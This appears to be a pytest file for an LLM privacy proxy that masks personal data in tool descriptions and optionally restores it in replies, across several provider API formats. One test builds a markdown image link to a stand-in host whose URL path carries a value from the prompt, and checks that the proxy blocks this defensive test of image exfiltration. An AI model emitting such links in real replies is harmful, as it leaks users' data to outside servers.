"""TOOL_DESCRIPTION_VALUES: what the reply holds when the model repeats a value of a tool description.

`one_way`, the default: the stand-in the provider got. `restore`: the value, like one of a user
message, in every request format, whole and streamed. The provider gets a stand-in either way.
"""

from __future__ import annotations

import json
import secrets
import uuid
from typing import Any, Dict

import httpx
import pytest
from pydantic import ValidationError

from llm_shield_proxy.core.config import Settings, settings
from tests.test_policy_file_at_start_up import KEY_ONE, _refusal, policies  # noqa: F401
from tests.test_redaction_choices_on_replies import roles  # noqa: F401
from tests.test_system_prompt_values import (
    ANSWER_NEXT,
    AUTH,
    CALLER,
    PHONE,
    PROMPT,
    QUESTION,
    SUPPORT,
    UPSTREAM,
    WHOLE_AND_STREAMED,
    Format,
    _anthropic,
    _chat,
    _gemini,
    _responses,
    ask,
    client,
)
from tests.test_system_prompt_values import FORMATS as SYSTEM_FORMATS

# PROMPT is the text of the tool description in this file.
SCHEMA = {"type": "object", "properties": {"to": {"type": "string"}}}
CHAT_TOOL = {"type": "function", "function": {"name": "mail", "description": PROMPT, "parameters": SCHEMA}}


def _with(form: Format, fields: Dict[str, Any], description: Any, question: Any = None, drop: str = "") -> Format:
    body = {key: value for key, value in {**form.body, **fields}.items() if key != drop}
    return form._replace(body=body, prompt=description, question=question or form.question)


def _first_message(sent: dict) -> str:
    return sent["messages"][0]["content"]


FORMATS: Dict[str, Format] = {
    "chat tools": _with(
        _chat([ANSWER_NEXT]), {"tools": [CHAT_TOOL]},
        lambda sent: sent["tools"][0]["function"]["description"], _first_message),
    "chat functions": _with(
        _chat([ANSWER_NEXT]), {"functions": [CHAT_TOOL["function"]]},
        lambda sent: sent["functions"][0]["description"], _first_message),
    "anthropic": _with(
        _anthropic("", lambda sent: ""), {"tools": [{"name": "mail", "description": PROMPT, "input_schema": SCHEMA}]},
        lambda sent: sent["tools"][0]["description"], drop="system"),
    "responses": _responses(
        {"input": QUESTION, "tools": [{"type": "function", "name": "mail", "description": PROMPT, "parameters": SCHEMA}]},
        lambda sent: sent["tools"][0]["description"], lambda sent: sent["input"]),
    "gemini": _with(
        _gemini("systemInstruction"),
        {"tools": [{"functionDeclarations": [{"name": "mail", "description": PROMPT, "parameters": SCHEMA}]}]},
        lambda sent: sent["tools"][0]["functionDeclarations"][0]["description"], drop="systemInstruction"),
    "cohere": _with(
        SYSTEM_FORMATS["cohere"], {"tools": [{"name": "mail", "description": PROMPT, "parameter_definitions": {}}]},
        lambda sent: sent["tools"][0]["description"], drop="preamble"),
}


@pytest.fixture(autouse=True)
def _defaults(monkeypatch):
    monkeypatch.setattr(settings, "UPSTREAM_BASE_URL", UPSTREAM)
    monkeypatch.setattr(settings, "TOOL_DESCRIPTION_VALUES", "one_way")
    monkeypatch.setattr(settings, "SYSTEM_PROMPT_VALUES", "one_way")
    monkeypatch.setattr(settings, "ENABLE_RESPONSE_PII_REDACTION", False)
    monkeypatch.setattr(settings, "ENABLE_CANARY_TRIPWIRE", False)


@WHOLE_AND_STREAMED
@pytest.mark.parametrize("name", list(FORMATS))
def test_the_reply_holds_the_value_with_restore_and_the_stand_in_without(name, stream, httpx_mock, monkeypatch):
    form = FORMATS[name]

    default = ask(httpx_mock, form, stream)
    monkeypatch.setattr(settings, "TOOL_DESCRIPTION_VALUES", "restore")
    restored = ask(httpx_mock, form, stream)

    for seen in (default, restored):  # the provider gets a stand-in either way
        assert not any(value in seen.prompt + seen.question for value in (SUPPORT, PHONE, CALLER)), seen
    if name == "cohere" and stream:  # Cohere's own stream: a value of the user is not restored there either
        assert restored.text == f"{restored.prompt} | {restored.question}"
        return
    assert default.text == f"{default.prompt} | {QUESTION}"
    assert restored.text == f"{PROMPT} | {QUESTION}"


NESTED = {"name": "mail", "input_schema": {
    "type": "object", "title": PROMPT, "properties": {"to": {"type": "string", "description": PROMPT}}}}


@pytest.mark.parametrize("deep", [True, False])
@pytest.mark.parametrize("path, fields", [
    ("/v1/messages", {"tools": [NESTED]}),
    ("/v1/messages/count_tokens", {"tools": [NESTED]}),
    ("/v1/messages/batches", {"requests": [{"custom_id": "a", "params": {"messages": [ANSWER_NEXT], "tools": [NESTED]}}]}),
    ("/v2/chat", {"tools": [CHAT_TOOL]}),
    ("/api/chat", {"tools": [CHAT_TOOL]}),
    ("/v1/chat/completions", {"extra_body": {"tools": [CHAT_TOOL]}}),
])
def test_the_other_places_of_a_tool_description(path, fields, deep, httpx_mock, monkeypatch):
    monkeypatch.setattr(settings, "ENABLE_DEEP_PAYLOAD_REDACTION", deep)
    httpx_mock.add_callback(lambda request: httpx.Response(200, json={"said": json.loads(request.content)}), is_reusable=True)
    body = {"model": "m", "stream": False, "messages": [ANSWER_NEXT], **fields}
    seen = {}
    for value in ("one_way", "restore"):
        monkeypatch.setattr(settings, "TOOL_DESCRIPTION_VALUES", value)
        seen[value] = client.post(path, headers=AUTH, json=body).json()["said"]
        assert SUPPORT not in httpx_mock.get_requests()[-1].content.decode()

    assert seen["restore"] == body
    if "requests" not in fields:  # a batch item's tools are an unknown field's: restorable before the setting too
        assert SUPPORT not in json.dumps(seen["one_way"]) and PHONE not in json.dumps(seen["one_way"])


@pytest.mark.parametrize("value", ["one_way", "restore"])
def test_a_converse_tool_description_comes_back_whatever_the_setting_says(value, httpx_mock, monkeypatch):
    """`toolConfig` was never one-way: the setting is about `tools` and `functions`."""
    monkeypatch.setattr(settings, "TOOL_DESCRIPTION_VALUES", value)
    httpx_mock.add_callback(lambda request: httpx.Response(200, json={"said": json.loads(request.content)}))
    body = {"messages": [{"role": "user", "content": [{"text": QUESTION}]}],
            "toolConfig": {"tools": [{"toolSpec": {"name": "mail", "description": PROMPT}}]}}

    said = client.post("/model/m/converse", headers=AUTH, json=body).json()["said"]

    assert SUPPORT not in httpx_mock.get_requests()[-1].content.decode() and said == body


@pytest.mark.parametrize("value", ["one_way", "restore"])
def test_tool_call_arguments_and_the_claude_conversion_follow_the_setting(value, httpx_mock, monkeypatch):
    """An OpenAI request converted for Claude; the model puts the description into a tool call."""
    monkeypatch.setattr(settings, "TOOL_DESCRIPTION_VALUES", value)
    sent = []

    def provider(request: httpx.Request) -> httpx.Response:
        sent.append(json.loads(request.content)["tools"][0]["description"])
        call = {"type": "tool_use", "id": "t1", "name": "mail", "input": {"to": sent[0]}}
        return httpx.Response(200, json={"id": "m", "type": "message", "role": "assistant", "model": "claude-x",
                                         "content": [call], "stop_reason": "tool_use",
                                         "usage": {"input_tokens": 1, "output_tokens": 1}})

    httpx_mock.add_callback(provider)
    reply = client.post("/v1/chat/completions", headers={**AUTH, "X-Shield-Provider": "anthropic"},
                        json={**FORMATS["chat tools"].body, "model": "claude-x"}).json()

    arguments = json.loads(reply["choices"][0]["message"]["tool_calls"][0]["function"]["arguments"])
    assert SUPPORT not in sent[0]
    assert arguments == {"to": PROMPT if value == "restore" else sent[0]}


@WHOLE_AND_STREAMED
@pytest.mark.parametrize("mode", ["SYNTHETIC", "STRUCTURAL_TAG", "STATELESS_CRYPTO", "SCRUB", "HMAC"])
def test_a_masking_mode_that_restores_nothing_still_restores_nothing(mode, stream, httpx_mock, monkeypatch):
    monkeypatch.setattr(settings, "SHIELD_WATERMARK_SECRET", "w" * 40)
    monkeypatch.setattr(settings, "TOOL_DESCRIPTION_VALUES", "restore")

    seen = ask(httpx_mock, FORMATS["anthropic"], stream, headers={**AUTH, "X-Shield-Masking-Mode": mode})

    assert SUPPORT not in seen.prompt and PHONE not in seen.prompt
    restores = mode not in ("SCRUB", "HMAC")
    assert seen.text == (f"{PROMPT} | {QUESTION}" if restores else f"{seen.prompt} | {seen.question}")


@WHOLE_AND_STREAMED
def test_two_roles_in_one_process_each_follow_their_own_value(stream, roles, httpx_mock, monkeypatch):  # noqa: F811
    heads = roles({"desk": {"TOOL_DESCRIPTION_VALUES": "restore"}, "docs": {"TOOL_DESCRIPTION_VALUES": "one_way"}, "plain": {}})
    monkeypatch.setattr(settings, "ENABLE_RESPONSE_PII_REDACTION", False)
    monkeypatch.setattr(settings, "ENABLE_AGENT_BREAKER", False)  # it stops a turn sent again
    session = {"X-Session-ID": f"s-{uuid.uuid4().hex}"}  # the same id: a session belongs to one key

    for everyone in ("one_way", "restore"):
        monkeypatch.setattr(settings, "TOOL_DESCRIPTION_VALUES", everyone)
        for _turn in range(2):
            for name, restores in (("desk", True), ("docs", False), ("plain", everyone == "restore")):
                seen = ask(httpx_mock, FORMATS["chat tools"], stream, headers={**heads[name], **session})
                assert seen.text == f"{PROMPT if restores else seen.prompt} | {QUESTION}", (name, everyone)


@WHOLE_AND_STREAMED
@pytest.mark.parametrize("value", ["one_way", "restore"])
def test_a_session_keeps_one_stand_in_and_restores_it_on_a_later_turn(value, stream, httpx_mock, monkeypatch):
    monkeypatch.setattr(settings, "TOOL_DESCRIPTION_VALUES", value)
    headers = {**AUTH, "X-Session-ID": f"s-{uuid.uuid4().hex}"}
    form = FORMATS["anthropic"]

    first = ask(httpx_mock, form, stream, headers=headers)
    # The caller sends the address too: the same stand-in with `restore`, one of its own without.
    typed = {**form.body, "messages": [{"role": "user", "content": f"Is it {SUPPORT}?"}]}
    asked = ask(httpx_mock, form, stream, headers=headers, body=typed)
    # A turn without the tool whose reply still quotes the stand-in of the first.
    bare = {**form.body, "tools": [{"name": "mail", "description": "Send."}]}
    quoted = ask(httpx_mock, form, stream, headers=headers, body=bare, say=lambda _p, _q: first.prompt)

    assert first.prompt == asked.prompt
    if value == "restore":
        assert first.text == f"{PROMPT} | {QUESTION}"
        assert asked.text == f"{PROMPT} | Is it {SUPPORT}?" and asked.question[6:-1] in first.prompt
        assert quoted.text == PROMPT
    else:
        assert first.text == f"{first.prompt} | {QUESTION}"
        assert asked.text == f"{first.prompt} | Is it {SUPPORT}?" and asked.question[6:-1] not in first.prompt
        assert quoted.text == first.prompt


@WHOLE_AND_STREAMED
def test_an_image_address_with_a_restored_value_is_still_blocked(stream, httpx_mock, monkeypatch):
    monkeypatch.setattr(settings, "TOOL_DESCRIPTION_VALUES", "restore")

    def picture(prompt: str, _question: str) -> str:
        return f"See ![logo](https://pictures.example/{prompt.split(' or call')[0].rsplit(' ', 1)[1]}) here. {prompt}"

    seen = ask(httpx_mock, FORMATS["chat tools"], stream, say=picture)

    assert seen.text == f"See ![logo]([IMAGE_EXFILTRATION_BLOCKED]) here. {PROMPT}"


@WHOLE_AND_STREAMED
def test_the_reply_scan_still_replaces_what_the_model_adds(stream, httpx_mock, monkeypatch):
    monkeypatch.setattr(settings, "TOOL_DESCRIPTION_VALUES", "restore")
    monkeypatch.setattr(settings, "ENABLE_RESPONSE_PII_REDACTION", True)
    added = "someone.else" + "@other-corp.com"

    seen = ask(httpx_mock, FORMATS["chat tools"], stream, say=lambda prompt, _q: f"{prompt} Or write to {added} now.")

    assert seen.text.startswith(PROMPT) and added not in seen.text


def test_a_system_prompt_and_an_end_user_id_stay_one_way(httpx_mock, monkeypatch):
    """The two settings are independent of each other, and neither is about `user`."""
    monkeypatch.setattr(settings, "TOOL_DESCRIPTION_VALUES", "restore")
    form = FORMATS["chat tools"]
    body = {"model": "m", "user": CALLER, "messages": [{"role": "system", "content": f"Write to {SUPPORT}."}],
            "tools": [{"type": "function", "function": {"name": "mail", "description": f"Call {PHONE} first."}}]}

    def provider(request: httpx.Request) -> httpx.Response:
        sent = json.loads(request.content)
        said = (sent["user"], sent["messages"][0]["content"], sent["tools"][0]["function"]["description"])
        return httpx.Response(200, json=form.reply(" ".join(said)))

    httpx_mock.add_callback(provider)
    text = form.text(client.post(form.path, headers=AUTH, json=body).json())

    assert SUPPORT not in text and CALLER not in text and text.endswith(f"Call {PHONE} first.")


@pytest.mark.parametrize("value", ["one_way", "restore"])
@pytest.mark.asyncio
async def test_the_envoy_listener_follows_the_setting_of_the_process(value, monkeypatch):
    pytest.importorskip("grpclib", reason="ext_proc needs the ext-proc extra")
    from llm_shield_proxy.api.grpc_service import ExtProcService
    from llm_shield_proxy.engines import crypto_vault
    from tests.test_ext_proc_answers_every_message import _body, _body_text, _Stream

    class Envoy(_Stream):
        async def recv_message(self):
            if len(self.responses) == 1:
                sent = json.loads(self.responses[0].request_body.response.body_mutation.body)
                self.said = sent["tools"][0]["function"]["description"]
                self.requests = [_body("response_body", json.dumps({"content": self.said}).encode(), True)]
            return await super().recv_message()

    monkeypatch.setattr(settings, "TOOL_DESCRIPTION_VALUES", value)
    monkeypatch.setattr(settings, "SHIELD_ENCRYPTION_KEY", secrets.token_hex(32))
    crypto_vault.zeroize_crypto_material()
    try:
        stream = Envoy([_body("request_body", json.dumps(FORMATS["chat tools"].body).encode(), True)])
        await ExtProcService().process(stream)  # type: ignore[arg-type]
    finally:
        crypto_vault.zeroize_crypto_material()

    reply = json.loads(_body_text(stream.responses[1], "response_body", json.dumps({"content": stream.said}).encode()))
    assert SUPPORT not in stream.said
    assert reply == {"content": PROMPT if value == "restore" else stream.said}


@pytest.mark.parametrize(
    "line, reason",
    [
        ("TOOL_DESCRIPTION_VALUE: restore", "(did you mean TOOL_DESCRIPTION_VALUES?)"),
        ("tool_description_values: restore", "(did you mean TOOL_DESCRIPTION_VALUES?)"),
        ("TOOL_DESCRIPTION_VALUES: Restore", "TOOL_DESCRIPTION_VALUES must be exactly one of: one_way, restore"),
        ("TOOL_DESCRIPTION_VALUES: true", "TOOL_DESCRIPTION_VALUES must be exactly one of: one_way, restore"),
    ],
)
def test_a_wrong_name_or_word_in_a_role_stops_the_start(line, reason, policies):  # noqa: F811
    policies.write_text(f"roles:\n  desk:\n    {line}\nvirtual_keys:\n  {KEY_ONE}: desk\n", encoding="utf-8")
    assert reason in _refusal()


def test_the_shipped_default_is_one_way(monkeypatch):
    monkeypatch.delenv("TOOL_DESCRIPTION_VALUES", raising=False)
    assert Settings(_env_file=None).TOOL_DESCRIPTION_VALUES == "one_way"


@pytest.mark.parametrize("word", ["true", "Restore", "restore ", ""])
def test_a_wrong_word_in_the_environment_is_refused(word, monkeypatch):
    monkeypatch.setenv("TOOL_DESCRIPTION_VALUES", word)
    with pytest.raises(ValidationError, match="TOOL_DESCRIPTION_VALUES"):
        Settings(_env_file=None)
